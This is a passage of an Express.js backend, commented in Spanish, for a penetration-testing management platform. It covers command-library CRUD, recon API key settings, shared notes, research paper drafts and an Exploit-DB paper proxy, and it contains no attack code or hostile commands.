  const tool = await qRow("SELECT * FROM arsenal_tools WHERE id=?", [id]);
  res.status(201).json(tool);
});

app.delete("/api/arsenal/tools/:id", auth(["admin"]), async (req, res) => {
  const tool = await qRow("SELECT * FROM arsenal_tools WHERE id=?", [req.params.id]);
  if (!tool) return res.status(404).json({ error: "No encontrado" });
  await qRun("DELETE FROM arsenal_commands WHERE tool_key=?", [tool.key_name]);
  await qRun("DELETE FROM arsenal_tools WHERE id=?", [req.params.id]);
  await auditLog(req.user.id, req.user.username, 'delete', 'arsenal_tool', req.params.id, `Herramienta: ${tool.label}`, req.ip);
  res.json({ ok: true });
});

app.get("/api/arsenal/commands", auth(), async (req, res) => {
  const cmds = await qRows(
    "SELECT c.*, u.full_name AS author_name FROM arsenal_commands c LEFT JOIN users u ON u.id=c.created_by ORDER BY c.tool_key, c.created_at"
  );
  res.json(cmds.map(c => ({ ...c, tags: jsonOLista(c.tags) })));
});

app.post("/api/arsenal/commands", auth(["admin"]), async (req, res) => {
  const { tool_key, phase, category, title, command, description, tags, notes, mitre_id } = req.body;
  if (!tool_key?.trim() || !title?.trim() || !command?.trim()) return res.status(400).json({ error: "tool_key, title y command son requeridos" });
  const id = uuidv4();
  await qRun(
    "INSERT INTO arsenal_commands (id,tool_key,phase,category,title,command,description,tags,notes,mitre_id,created_by) VALUES (?,?,?,?,?,?,?,?,?,?,?)",
    [id, tool_key.trim(), phase||'general', category?.trim()||'General', title.trim(), command.trim(),
     description?.trim()||null, JSON.stringify(tags||[]), notes?.trim()||null, mitre_id?.trim()||null, req.user.id]
  );
  await auditLog(req.user.id, req.user.username, 'create', 'arsenal_command', id, `Comando: ${title}`, req.ip);
  const cmd = await qRow("SELECT c.*, u.full_name AS author_name FROM arsenal_commands c LEFT JOIN users u ON u.id=c.created_by WHERE c.id=?", [id]);
  res.status(201).json({ ...cmd, tags: jsonOLista(cmd.tags) });
});

app.put("/api/arsenal/commands/:id", auth(["admin"]), async (req, res) => {
  const cmd = await qRow("SELECT * FROM arsenal_commands WHERE id=?", [req.params.id]);
  if (!cmd) return res.status(404).json({ error: "No encontrado" });
  const { phase, category, title, command, description, tags, notes, mitre_id } = req.body;
  await qRun(
    "UPDATE arsenal_commands SET phase=?,category=?,title=?,command=?,description=?,tags=?,notes=?,mitre_id=? WHERE id=?",
    [phase||cmd.phase, category?.trim()||cmd.category, title?.trim()||cmd.title, command?.trim()||cmd.command,
     description?.trim()||null, JSON.stringify(tags||[]), notes?.trim()||null, mitre_id?.trim()||null, req.params.id]
  );
  const updated = await qRow("SELECT c.*, u.full_name AS author_name FROM arsenal_commands c LEFT JOIN users u ON u.id=c.created_by WHERE c.id=?", [req.params.id]);
  res.json({ ...updated, tags: jsonOLista(updated.tags) });
});

app.delete("/api/arsenal/commands/:id", auth(["admin"]), async (req, res) => {
  const cmd = await qRow("SELECT * FROM arsenal_commands WHERE id=?", [req.params.id]);
  if (!cmd) return res.status(404).json({ error: "No encontrado" });
  await qRun("DELETE FROM arsenal_commands WHERE id=?", [req.params.id]);
  await auditLog(req.user.id, req.user.username, 'delete', 'arsenal_command', req.params.id, `Comando: ${cmd.title}`, req.ip);
  res.json({ ok: true });
});

// ── Arsenal command overrides (edit/delete built-ins) ────────────────────────
app.get("/api/arsenal/cmd-overrides", auth(), async (req, res) => {
  const rows = await qRows("SELECT * FROM cmd_overrides");
  res.json(rows.map(r => ({ ...r, tags: jsonOLista(r.tags) })));
});

app.put("/api/arsenal/cmd-overrides/:id", auth(["admin"]), async (req, res) => {
  const { title, command, description, phase, category, tags, notes, mitre_id } = req.body;
  await qRun(
    `INSERT INTO cmd_overrides (item_id,title,command,description,phase,category,tags,notes,mitre_id,hidden,updated_by,updated_at)
     VALUES (?,?,?,?,?,?,?,?,?,0,?,NOW())
     ON DUPLICATE KEY UPDATE title=VALUES(title),command=VALUES(command),description=VALUES(description),
       phase=VALUES(phase),category=VALUES(category),tags=VALUES(tags),notes=VALUES(notes),
       mitre_id=VALUES(mitre_id),hidden=0,updated_by=VALUES(updated_by),updated_at=NOW()`,
    [req.params.id, title?.trim()||null, command?.trim()||null, description?.trim()||null,
     phase||null, category?.trim()||null, JSON.stringify(tags||[]),
     notes?.trim()||null, mitre_id?.trim()||null, req.user.id]
  );
  const row = await qRow("SELECT * FROM cmd_overrides WHERE item_id=?", [req.params.id]);
  await auditLog(req.user.id, req.user.username, 'update', 'cmd_override', req.params.id, `Override cmd: ${req.params.id}`, req.ip);
  res.json({ ...row, tags: jsonOLista(row.tags) });
});

app.delete("/api/arsenal/cmd-overrides/:id", auth(["admin"]), async (req, res) => {
  await qRun(
    `INSERT INTO cmd_overrides (item_id,hidden,updated_by,updated_at) VALUES (?,1,?,NOW())
     ON DUPLICATE KEY UPDATE hidden=1,updated_by=VALUES(updated_by),updated_at=NOW()`,
    [req.params.id, req.user.id]
  );
  await auditLog(req.user.id, req.user.username, 'delete', 'cmd_override', req.params.id, `Ocultar cmd built-in: ${req.params.id}`, req.ip);
  res.json({ ok: true });
});

// ── Script overrides (edit/delete built-ins) ──────────────────────────────────
app.get("/api/scripts/overrides", auth(), async (req, res) => {
  const rows = await qRows("SELECT * FROM script_overrides");
  res.json(rows.map(r => ({
    ...r,
    mitre_ids:     jsonOLista(r.mitre_ids),
    related_tools: jsonOLista(r.related_tools),
    tags:          jsonOLista(r.tags),
  })));
});

app.put("/api/scripts/overrides/:id", auth(["admin"]), async (req, res) => {
  const { name, description, category, platform, language, content, mitre_ids, related_tools, tags, notes, severity, script_type } = req.body;
  await qRun(
    `INSERT INTO script_overrides (item_id,name,description,category,platform,language,content,mitre_ids,related_tools,tags,notes,severity,script_type,hidden,updated_by,updated_at)
     VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,0,?,NOW())
     ON DUPLICATE KEY UPDATE name=VALUES(name),description=VALUES(description),category=VALUES(category),
       platform=VALUES(platform),language=VALUES(language),content=VALUES(content),
       mitre_ids=VALUES(mitre_ids),related_tools=VALUES(related_tools),tags=VALUES(tags),
       notes=VALUES(notes),severity=VALUES(severity),script_type=VALUES(script_type),
       hidden=0,updated_by=VALUES(updated_by),updated_at=NOW()`,
    [req.params.id, name?.trim()||null, description?.trim()||null, category?.trim()||'General',
     platform||'linux', language||'bash', content?.trim()||null,
     JSON.stringify(mitre_ids||[]), JSON.stringify(related_tools||[]), JSON.stringify(tags||[]),
     notes?.trim()||null, severity||'info', script_type||'detection', req.user.id]
  );
  const row = await qRow("SELECT * FROM script_overrides WHERE item_id=?", [req.params.id]);
  await auditLog(req.user.id, req.user.username, 'update', 'script_override', req.params.id, `Override script: ${req.params.id}`, req.ip);
  res.json({
    ...row,
    mitre_ids:     jsonOLista(row.mitre_ids),
    related_tools: jsonOLista(row.related_tools),
    tags:          jsonOLista(row.tags),
  });
});

app.delete("/api/scripts/overrides/:id", auth(["admin"]), async (req, res) => {
  await qRun(
    `INSERT INTO script_overrides (item_id,hidden,updated_by,updated_at) VALUES (?,1,?,NOW())
     ON DUPLICATE KEY UPDATE hidden=1,updated_by=VALUES(updated_by),updated_at=NOW()`,
    [req.params.id, req.user.id]
  );
  await auditLog(req.user.id, req.user.username, 'delete', 'script_override', req.params.id, `Ocultar script built-in: ${req.params.id}`, req.ip);
  res.json({ ok: true });
});

// INTEGRATIONS - RECON API KEYS (stored in settings table)
// ─────────────────────────────────────────────────────────────────────────────
const RECON_KEY_SERVICES = ["shodan", "virustotal", "censys"];

app.get("/api/integrations/recon-keys", auth(["admin"]), async (req, res) => {
  const keys = {};
  for (const svc of RECON_KEY_SERVICES) {
    const row = await qRow("SELECT `value` FROM settings WHERE `key`=?", [`recon_key_${svc}`]);
    keys[svc] = row?.value ? "***configured***" : "";
  }
  res.json({ keys });
});

app.put("/api/integrations/recon-keys", auth(["admin"]), async (req, res) => {
  const { keys } = req.body;
  if (!keys || typeof keys !== "object") return res.status(400).json({ error: "keys requerido" });
  for (const [svc, val] of Object.entries(keys)) {
    if (!RECON_KEY_SERVICES.includes(svc)) continue;
    if (val === "" || val === null) {
      await qRun("DELETE FROM settings WHERE `key`=?", [`recon_key_${svc}`]);
    } else if (val && val !== "***configured***") {
      await qRun("INSERT INTO settings (`key`,`value`) VALUES (?,?) ON DUPLICATE KEY UPDATE `value`=?", [`recon_key_${svc}`, val, val]);
    }
  }
  auditLog(req.user.id, req.user.username, "update_recon_keys", "settings", null, null, req.ip);
  res.json({ ok: true });
});

app.get("/api/integrations/recon-keys/status", auth(), async (req, res) => {
  const status = {};
  for (const svc of RECON_KEY_SERVICES) {
    const row = await qRow("SELECT `value` FROM settings WHERE `key`=?", [`recon_key_${svc}`]);
    status[svc] = !!(row?.value);
  }
  res.json({ status });
});

// ─────────────────────────────────────────────────────────────────────────────
// INTEGRATIONS - RECON QUERY (Shodan + free APIs)
// ─────────────────────────────────────────────────────────────────────────────
app.post("/api/integrations/recon/query", auth(), async (req, res) => {
  const { target } = req.body;
  if (!target || !target.trim()) return res.status(400).json({ error: "target es requerido" });

  // Load API keys
  const apiKeys = {};
  for (const svc of RECON_KEY_SERVICES) {
    const row = await qRow("SELECT `value` FROM settings WHERE `key`=?", [`recon_key_${svc}`]);
    if (row?.value) apiKeys[svc] = row.value;
  }

  try {
    const result = await reconInt.queryTarget(target.trim(), apiKeys);
    auditLog(req.user.id, req.user.username, "recon_query", "recon", null, `target=${target.trim()}`, req.ip);
    res.json(result);
  } catch (e) {
    res.status(500).json({ error: e.message });
  }
});

// ── Notas ─────────────────────────────────────────────────────────────────────

// MySQL devuelve JSON columns como string - parseamos tags antes de enviar
const parseNote = (n) => n ? { ...n, tags: typeof n.tags === "string" ? JSON.parse(n.tags || "[]") : (n.tags || []) } : n;

// ── Lista de usuarios disponibles para compartir (sin req de admin) ──────────
app.get("/api/notes/users", auth(), async (req, res) => {
  const rows = await qRows(
    "SELECT id, username, full_name FROM users WHERE is_active=1 AND id != ? ORDER BY full_name",
    [req.user.id]
  );
  res.json(rows);
});

// ── GET /api/notes - propias + compartidas conmigo ────────────────────────────
app.get("/api/notes", auth(), async (req, res) => {
  const { search, engagement_id, pinned, tag } = req.query;
  const uid = req.user.id;

  // Construye filtros adicionales y acumula params en el array recibido
  const buildFilters = (params) => {
    let where = "";
    if (search) { where += " AND (n.title LIKE ? OR n.content LIKE ?)"; params.push(`%${search}%`, `%${search}%`); }
    if (engagement_id) { where += " AND n.engagement_id=?"; params.push(engagement_id); }
    if (pinned === "1") where += " AND n.is_pinned=1";
    if (tag) { where += " AND JSON_CONTAINS(n.tags, ?)"; params.push(JSON.stringify(tag)); }
    return where;
  };

  const ownedParams = [uid];
  const ownedRows = await qRows(
    `SELECT n.* FROM notes n WHERE n.user_id=?${buildFilters(ownedParams)} ORDER BY n.is_pinned DESC, n.updated_at DESC`,
    ownedParams
  );

  const sharedParams = [uid];
  const sharedRows = await qRows(
    `SELECT n.*, u.full_name AS owner_name, u.username AS owner_username
     FROM notes n
     JOIN note_shares ns ON ns.note_id=n.id AND ns.user_id=?
     JOIN users u ON u.id=n.user_id
     WHERE 1=1${buildFilters(sharedParams)}`,
    sharedParams
  );

  const owned  = ownedRows.map(n => ({ ...parseNote(n), is_owner: true }));
  const shared = sharedRows.map(n => ({ ...parseNote(n), is_owner: false }));

  const all = [...owned, ...shared].sort((a, b) => {
    const pa = a.is_pinned ? 1 : 0;
    const pb = b.is_pinned ? 1 : 0;
    if (pb !== pa) return pb - pa;
    return new Date(b.updated_at).getTime() - new Date(a.updated_at).getTime();
  });

  res.json(all);
});

// ── GET /api/notes/:id - dueño o usuario con acceso compartido ────────────────
app.get("/api/notes/:id", auth(), async (req, res) => {
  const uid = req.user.id;
  let note = await qRow("SELECT * FROM notes WHERE id=? AND user_id=?", [req.params.id, uid]);
  if (note) return res.json({ ...parseNote(note), is_owner: true });

  // Intentar acceso compartido
  note = await qRow(
    `SELECT n.*, u.full_name AS owner_name, u.username AS owner_username
     FROM notes n
     JOIN note_shares ns ON ns.note_id=n.id AND ns.user_id=?
     JOIN users u ON u.id=n.user_id
     WHERE n.id=?`,
    [uid, req.params.id]
  );
  if (!note) return res.status(404).json({ error: "Nota no encontrada" });
  res.json({ ...parseNote(note), is_owner: false });
});

app.post("/api/notes", auth(), async (req, res) => {
  const { title, content = "", tags = [], is_pinned = 0, engagement_id = null } = req.body;
  if (!title || !title.trim()) return res.status(400).json({ error: "El título es requerido" });
  const id = crypto.randomUUID();
  await qRun(
    "INSERT INTO notes (id, user_id, title, content, tags, is_pinned, engagement_id) VALUES (?,?,?,?,?,?,?)",
    [id, req.user.id, title.trim(), content, JSON.stringify(tags), is_pinned ? 1 : 0, engagement_id || null]
  );
  const note = await qRow("SELECT * FROM notes WHERE id=?", [id]);
  auditLog(req.user.id, req.user.username, "note_create", "notes", id, `title=${title.trim()}`, req.ip);
  res.status(201).json({ ...parseNote(note), is_owner: true });
});

app.put("/api/notes/:id", auth(), async (req, res) => {
  const note = await qRow("SELECT id FROM notes WHERE id=? AND user_id=?", [req.params.id, req.user.id]);
  if (!note) return res.status(403).json({ error: "Solo el dueño puede editar la nota" });
  const { title, content, tags, is_pinned, engagement_id } = req.body;
  const fields = [];
  const params = [];
  if (title !== undefined) { fields.push("title=?"); params.push(title.trim()); }
  if (content !== undefined) { fields.push("content=?"); params.push(content); }
  if (tags !== undefined) { fields.push("tags=?"); params.push(JSON.stringify(tags)); }
  if (is_pinned !== undefined) { fields.push("is_pinned=?"); params.push(is_pinned ? 1 : 0); }
  if (engagement_id !== undefined) { fields.push("engagement_id=?"); params.push(engagement_id || null); }
  if (!fields.length) return res.status(400).json({ error: "Nada que actualizar" });
  params.push(req.params.id);
  await qRun(`UPDATE notes SET ${fields.join(",")} WHERE id=?`, params);
  const updated = await qRow("SELECT * FROM notes WHERE id=?", [req.params.id]);
  res.json({ ...parseNote(updated), is_owner: true });
});

app.delete("/api/notes/:id", auth(), async (req, res) => {
  const note = await qRow("SELECT id FROM notes WHERE id=? AND user_id=?", [req.params.id, req.user.id]);
  if (!note) return res.status(403).json({ error: "Solo el dueño puede eliminar la nota" });
  await qRun("DELETE FROM notes WHERE id=?", [req.params.id]);
  auditLog(req.user.id, req.user.username, "note_delete", "notes", req.params.id, "", req.ip);
  res.json({ ok: true });
});

// ── Compartir nota ─────────────────────────────────────────────────────────────

// GET /api/notes/:id/shares - lista de usuarios con acceso (solo dueño)
app.get("/api/notes/:id/shares", auth(), async (req, res) => {
  const note = await qRow("SELECT id FROM notes WHERE id=? AND user_id=?", [req.params.id, req.user.id]);
  if (!note) return res.status(403).json({ error: "Solo el dueño puede ver los accesos" });
  const rows = await qRows(
    `SELECT u.id, u.username, u.full_name
     FROM note_shares ns JOIN users u ON u.id=ns.user_id
     WHERE ns.note_id=? ORDER BY u.full_name`,
    [req.params.id]
  );
  res.json(rows);
});

// POST /api/notes/:id/share - compartir con un usuario (solo dueño)
app.post("/api/notes/:id/share", auth(), async (req, res) => {
  const note = await qRow("SELECT id FROM notes WHERE id=? AND user_id=?", [req.params.id, req.user.id]);
  if (!note) return res.status(403).json({ error: "Solo el dueño puede compartir la nota" });
  const { user_id } = req.body;
  if (!user_id) return res.status(400).json({ error: "user_id requerido" });
  if (user_id === req.user.id) return res.status(400).json({ error: "No podés compartir contigo mismo" });
  const target = await qRow("SELECT id FROM users WHERE id=? AND is_active=1", [user_id]);
  if (!target) return res.status(404).json({ error: "Usuario no encontrado" });
  await qRun("INSERT IGNORE INTO note_shares (note_id, user_id) VALUES (?,?)", [req.params.id, user_id]);
  auditLog(req.user.id, req.user.username, "note_share", "notes", req.params.id, `shared_with=${user_id}`, req.ip);
  res.json({ ok: true });
});

// DELETE /api/notes/:id/share/:userId - revocar acceso (solo dueño)
app.delete("/api/notes/:id/share/:userId", auth(), async (req, res) => {
  const note = await qRow("SELECT id FROM notes WHERE id=? AND user_id=?", [req.params.id, req.user.id]);
  if (!note) return res.status(403).json({ error: "Solo el dueño puede revocar accesos" });
  await qRun("DELETE FROM note_shares WHERE note_id=? AND user_id=?", [req.params.id, req.params.userId]);
  res.json({ ok: true });
});

// ── Papers ────────────────────────────────────────────────────────────────────
app.get("/api/papers", auth(), async (req, res) => {
  const rows = await qRows(
    `SELECT id, title, template, category, tags, authors, date, cve_id, cvss_score, status, created_at, updated_at
     FROM papers WHERE user_id=? ORDER BY updated_at DESC`,
    [req.user.id]
  );
  res.json(rows);
});

app.get("/api/papers/:id", auth(), async (req, res) => {
  const row = await qRow("SELECT * FROM papers WHERE id=? AND user_id=?", [req.params.id, req.user.id]);
  if (!row) return res.status(404).json({ error: "Paper no encontrado" });
  res.json(row);
});

app.post("/api/papers", auth(), async (req, res) => {
  const id = uuidv4();
  const {
    title='', template='blackhat', category='vuln_research',
    tags='', authors='', date='',
    cve_id=null, advisory_url=null, cvss_vector=null, cvss_score=null,
    abstract_text='', introduction='', background='', threat_model='',
    methodology='', vuln_description='', root_cause='', impact='',
    evidence='', severity_section='', mitigations='', ethics='',
    conclusions='', references_text='', disclosure_timeline='', appendices='',
    status='draft',
  } = req.body;
  await qRun(
    `INSERT INTO papers
      (id,user_id,title,template,category,tags,authors,date,cve_id,advisory_url,cvss_vector,cvss_score,
       abstract_text,introduction,background,threat_model,methodology,vuln_description,root_cause,impact,
       evidence,severity_section,mitigations,ethics,conclusions,references_text,disclosure_timeline,appendices,status)
     VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)`,
    [id, req.user.id, title, template, category, tags, authors, date, cve_id, advisory_url, cvss_vector, cvss_score,
     abstract_text, introduction, background, threat_model, methodology, vuln_description, root_cause, impact,
     evidence, severity_section, mitigations, ethics, conclusions, references_text, disclosure_timeline, appendices, status]
  );
  res.json({ id });
});

app.put("/api/papers/:id", auth(), async (req, res) => {
  const row = await qRow("SELECT id FROM papers WHERE id=? AND user_id=?", [req.params.id, req.user.id]);
  if (!row) return res.status(404).json({ error: "Paper no encontrado" });
  const {
    title, template, category, tags, authors, date,
    cve_id, advisory_url, cvss_vector, cvss_score,
    abstract_text, introduction, background, threat_model, methodology,
    vuln_description, root_cause, impact, evidence, severity_section,
    mitigations, ethics, conclusions, references_text, disclosure_timeline,
    appendices, status,
  } = req.body;
  await qRun(
    `UPDATE papers SET
      title=?,template=?,category=?,tags=?,authors=?,date=?,
      cve_id=?,advisory_url=?,cvss_vector=?,cvss_score=?,
      abstract_text=?,introduction=?,background=?,threat_model=?,methodology=?,
      vuln_description=?,root_cause=?,impact=?,evidence=?,severity_section=?,
      mitigations=?,ethics=?,conclusions=?,references_text=?,disclosure_timeline=?,
      appendices=?,status=?
     WHERE id=?`,
    [title, template, category, tags, authors, date,
     cve_id, advisory_url, cvss_vector, cvss_score,
     abstract_text, introduction, background, threat_model, methodology,
     vuln_description, root_cause, impact, evidence, severity_section,
     mitigations, ethics, conclusions, references_text, disclosure_timeline,
     appendices, status, req.params.id]
  );
  res.json({ ok: true });
});

app.delete("/api/papers/:id", auth(), async (req, res) => {
  const row = await qRow("SELECT id FROM papers WHERE id=? AND user_id=?", [req.params.id, req.user.id]);
  if (!row) return res.status(404).json({ error: "Paper no encontrado" });
  await qRun("DELETE FROM papers WHERE id=?", [req.params.id]);
  res.json({ ok: true });
});

// ── Exploit-DB proxy ──────────────────────────────────────────────────────────
function edbFetch(urlStr, redirects = 3) {
  return new Promise((resolve, reject) => {
    const u = new URL(urlStr);
    const opts = {
      hostname: u.hostname,
      path:     u.pathname + u.search,
      headers: {
        "Accept":            "application/json, text/html, */*",
        "Accept-Language":   "en-US,en;q=0.9",
        "X-Requested-With":  "XMLHttpRequest",
        "User-Agent":        "Mozilla/5.0 (X11; Linux x86_64) Gungnir/1.0 SecurityResearch",
        "Referer":           "https://www.exploit-db.com/papers",
        "Cache-Control":     "no-cache",
      },
    };
    const req = https.get(opts, (res) => {
      if ((res.statusCode === 301 || res.statusCode === 302 || res.statusCode === 307) && res.headers.location && redirects > 0) {
        const next = res.headers.location.startsWith("http") ? res.headers.location : `https://${u.hostname}${res.headers.location}`;
        return edbFetch(next, redirects - 1).then(resolve).catch(reject);
      }
      const chunks = [];
      res.on("data", c => chunks.push(c));
      res.on("end", () => resolve({ status: res.statusCode, headers: res.headers, body: Buffer.concat(chunks) }));
    });
    req.on("error", reject);
    req.setTimeout(15000, () => { req.destroy(); reject(new Error("Timeout Exploit-DB")); });
  });
}

app.get("/api/exploitdb/search", auth(), async (req, res) => {
  const q = String(req.query.q || "").trim();
  if (!q || q.length < 2)  return res.status(400).json({ error: "Ingresá al menos 2 caracteres" });
  if (q.length > 120)       return res.status(400).json({ error: "Query demasiado larga" });
  try {
    const url = `https://www.exploit-db.com/search?action=search&q=${encodeURIComponent(q)}&papers=1`;
    const r   = await edbFetch(url);
    if (r.status !== 200) return res.status(502).json({ error: `Exploit-DB respondió HTTP ${r.status}` });
    let data;
    try { data = JSON.parse(r.body.toString("utf8")); }
    catch { return res.status(502).json({ error: "Respuesta inesperada de Exploit-DB" }); }
    const papers = (data.data || []).map(p => ({
      id:     p.id,
      title:  p.title || p.description || "(sin título)",
      author: p.author?.name || p.author || "",
      date:   p.date || p.date_published || "",
      file:   p.file || "",
      edb_id: p.id,
    }));
    res.json({ total: data.recordsFiltered || papers.length, papers });
  } catch (e) {
    console.error("[EDB SEARCH]", e.message);
    res.status(502).json({ error: `Error al consultar Exploit-DB: ${e.message}` });
  }
});

app.get("/api/exploitdb/paper/:id", auth(), async (req, res) => {
  const id = parseInt(req.params.id, 10);
  if (!id || id < 1 || id > 9999999) return res.status(400).json({ error: "ID inválido" });
  try {
    const r = await edbFetch(`https://www.exploit-db.com/download/${id}`);
    if (r.status === 200) {
      const ct = (r.headers["content-type"] || "").toLowerCase();
      if (ct.includes("pdf")) {
        res.set({ "Content-Type": "application/pdf", "Content-Disposition": `attachment; filename="exploitdb_paper_${id}.pdf"`, "Content-Length": r.body.length });
        return res.send(r.body);
      }
      return res.status(422).json({ error: "Este entry no tiene versión PDF.", hint: `https://www.exploit-db.com/papers/${id}`, type: ct || "text" });
    }
    if (r.status === 404) return res.status(404).json({ error: "Paper no encontrado en Exploit-DB" });
  } catch (e) {
    console.error("[EDB DOWNLOAD]", e.message);
    res.status(502).json({ error: `Error al descargar: ${e.message}` });
    return;
  }
  res.status(404).json({ error: "Paper no encontrado en Exploit-DB" });
});

app.get("/api/exploitdb/saved", auth(), async (req, res) => {
  try {
    const rows = await qRows(
      "SELECT id, edb_id, title, author, edb_date, notes, saved_at FROM saved_edb_papers WHERE user_id=? ORDER BY saved_at DESC",
      [req.user.id]
    );
    res.json(rows);
  } catch (e) { res.status(500).json({ error: e.message }); }
});

app.post("/api/exploitdb/saved/:edb_id", auth(), async (req, res) => {
  try {
    const edbId = String(req.params.edb_id || "").replace(/\D/g, "");
    if (!edbId) return res.status(400).json({ error: "edb_id inválido" });
    const { title="", author="", edb_date="", notes="" } = req.body || {};
    const existing = await qRow("SELECT id FROM saved_edb_papers WHERE user_id=? AND edb_id=?", [req.user.id, edbId]);
    if (existing) return res.status(409).json({ error: "Este paper ya está guardado", id: existing.id });
    let pdfBuf = null;
    const timeout = (url) => Promise.race([edbFetch(url), new Promise((_, rej) => setTimeout(() => rej(new Error("timeout")), 8000))]);
    try {
      const gr = await timeout(`https://www.exploit-db.com/download/${edbId}`);
      if (gr.status === 200 && gr.headers["content-type"]?.includes("application/pdf")) pdfBuf = gr.body;
    } catch (_) {}
    if (!pdfBuf) {
      try {
        const hr = await timeout(`https://www.exploit-db.com/papers/${edbId}`);
        if (hr.status === 200) {
          const match = hr.body.toString("utf8").match(/href="(\/download\/\d+|[^"]+\.pdf[^"]*)"/i);
          if (match) {
            const pdfUrl = match[1].startsWith("http") ? match[1] : `https://www.exploit-db.com${match[1]}`;
            const pr = await timeout(pdfUrl);
            if (pr.status === 200 && pr.headers["content-type"]?.includes("pdf")) pdfBuf = pr.body;
          }
        }
      } catch (_) {}
    }
    const id = uuidv4();
    await qRun("INSERT INTO saved_edb_papers (id, user_id, edb_id, title, author, edb_date, notes, pdf_data) VALUES (?,?,?,?,?,?,?,?)",
      [id, req.user.id, edbId, title, author, edb_date, notes, pdfBuf]);
    res.json({ id, edb_id: edbId, pdf_available: !!pdfBuf });
  } catch (e) { res.status(500).json({ error: e.message }); }
});

app.put("/api/exploitdb/saved/:id", auth(), async (req, res) => {
  const row = await qRow("SELECT id FROM saved_edb_papers WHERE id=? AND user_id=?", [req.params.id, req.user.id]);
  if (!row) return res.status(404).json({ error: "No encontrado" });
  await qRun("UPDATE saved_edb_papers SET notes=? WHERE id=?", [req.body.notes || "", req.params.id]);
  res.json({ ok: true });
});

app.delete("/api/exploitdb/saved/:id", auth(), async (req, res) => {
  const row = await qRow("SELECT id FROM saved_edb_papers WHERE id=? AND user_id=?", [req.params.id, req.user.id]);
  if (!row) return res.status(404).json({ error: "No encontrado" });
  await qRun("DELETE FROM saved_edb_papers WHERE id=?", [req.params.id]);
  res.json({ ok: true });
});

app.get("/api/exploitdb/saved/:id/pdf", auth(), async (req, res) => {
  try {
    const row = await qRow("SELECT id, edb_id, title, pdf_data FROM saved_edb_papers WHERE id=? AND user_id=?", [req.params.id, req.user.id]);
    if (!row) return res.status(404).json({ error: "No encontrado" });
    if (row.pdf_data) {
      res.set({ "Content-Type": "application/pdf", "Content-Disposition": `attachment; filename="exploitdb_${row.edb_id}.pdf"`, "Content-Length": row.pdf_data.length });
      return res.send(row.pdf_data);
    }
    let pdfBuf = null;
    try {
      const gr = await edbFetch(`https://www.exploit-db.com/download/${row.edb_id}`);
      if (gr.status === 200 && gr.headers["content-type"]?.includes("application/pdf")) pdfBuf = gr.body;
    } catch (_) {}
    if (!pdfBuf) {
      try {
        const hr = await edbFetch(`https://www.exploit-db.com/papers/${row.edb_id}`);
        if (hr.status === 200) {
          const match = hr.body.toString("utf8").match(/href="(\/download\/\d+|[^"]+\.pdf[^"]*)"/i);
          if (match) {
            const pdfUrl = match[1].startsWith("http") ? match[1] : `https://www.exploit-db.com${match[1]}`;
            const pr = await edbFetch(pdfUrl);
            if (pr.status === 200 && pr.headers["content-type"]?.includes("pdf")) pdfBuf = pr.body;
          }
        }
      } catch (_) {}
    }
    if (!pdfBuf) return res.status(404).json({ error: "PDF no disponible" });
    try { await qRun("UPDATE saved_edb_papers SET pdf_data=? WHERE id=?", [pdfBuf, row.id]); } catch (_) {}
    res.set({ "Content-Type": "application/pdf", "Content-Disposition": `attachment; filename="exploitdb_${row.edb_id}.pdf"`, "Content-Length": pdfBuf.length });
    res.send(pdfBuf);
  } catch (e) { res.status(500).json({ error: e.message }); }
});

if (fs.existsSync(DIST)) {
  // /version.json sin caché: el aviso de versión nueva lo consulta y, si quedara guardado, nunca avisaría.
  app.use(express.static(DIST, { setHeaders: (res, p) => { if (path.basename(p) === "version.json") res.setHeader("Cache-Control", "no-store"); } }));
  app.get("*", (_, res) => res.sendFile(path.join(DIST, "index.html")));
}

// ── Error handler ─────────────────────────────────────────────────────────────
app.use((err, req, res, next) => {
  // JSON parse errors from express.json() middleware
  if (err.type === 'entity.parse.failed' || err instanceof SyntaxError) {
    return res.status(400).json({ error: "JSON inválido en el cuerpo de la petición" });
  }
  console.error("[GUNGNIR] Error:", err.message);
  res.status(500).json({ error: "Error interno del servidor" });
});

// ── Start ─────────────────────────────────────────────────────────────────────
initDB().then(() => {
  // Con las tablas ya creadas: completar la prioridad que falte y la descarga diaria de KEV y EPSS
  // (VULN_FUENTES_EXTERNAS=0 la apaga en instalaciones sin salida a internet).
  vulnerabilidadesApi.enriquecimiento.programar();
  app.listen(PORT, () => {
    console.log(`[GUNGNIR] Servidor corriendo en puerto ${PORT}`);
    console.log(`[GUNGNIR] Env: ${process.env.NODE_ENV || 'development'}`);
  });
}).catch((err) => {
  console.error("[GUNGNIR] Error al inicializar DB:", err);
  process.exit(1);
});
